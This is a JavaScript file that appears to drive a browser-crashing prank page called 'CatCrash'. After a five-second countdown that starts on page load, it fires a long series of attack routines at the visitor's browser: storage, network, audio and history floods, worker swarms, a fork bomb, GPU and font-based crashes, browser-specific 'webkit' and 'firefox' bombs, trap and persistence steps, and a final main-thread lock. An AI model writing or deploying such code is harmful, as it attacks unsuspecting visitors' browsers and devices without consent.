(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    CC.fillBackground = function () {
        const bg = document.getElementById('bg');
        if (!bg) return;
        const frag = document.createDocumentFragment();
        for (let i = 0; i < 400; i++) {
            const s = document.createElement('span');
            s.textContent = 'made by comedymoon';
            frag.appendChild(s);
        }
        bg.appendChild(frag);
    };

    CC.ignite = function () {
        // quiet prep, nothing here should kill the tab on its own
        CC.try(CC.armGestures);
        CC.try(CC.traps);
        CC.try(CC.persist);
        CC.try(CC.storageBomb);
        CC.try(CC.netBomb);
        CC.try(CC.audioBomb);
        CC.try(CC.historyFlood);
        CC.try(CC.blinkSoft);
        CC.try(CC.v8Bomb);
        CC.try(CC.webgpuBomb);

        // load it up
        CC.later(300, CC.mediaBomb);
        CC.later(500, CC.workerSwarm);
        CC.later(700, CC.mimeBomb);
        CC.later(900, CC.autoSigninBomb);
        CC.later(1000, CC.domMayhem);
        CC.later(1500, CC.fontUafBomb);
        CC.later(1500, CC.popoverBomb);
        CC.later(1800, CC.xsltBomb);
        CC.later(2500, CC.forkBomb);
        CC.later(3000, CC.webglBomb);
        CC.later(3200, CC.webkitBomb);
        CC.later(3500, CC.firefoxBomb);

        // freeze
        CC.later(6000, CC.mainLock);
    };

    CC.start = function () {
        CC.fillBackground();

        const timerDisplay = document.getElementById('timer');
        let timeLeft = 5;
        if (timerDisplay) timerDisplay.textContent = timeLeft;

        const countdown = setInterval(function () {
            timeLeft--;
            if (timerDisplay) timerDisplay.textContent = timeLeft;
            if (timeLeft <= 0) {
                clearInterval(countdown);
                CC.ignite();
            }
        }, 1000);
    };

    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', CC.start);
    } else {
        CC.start();
    }
})();
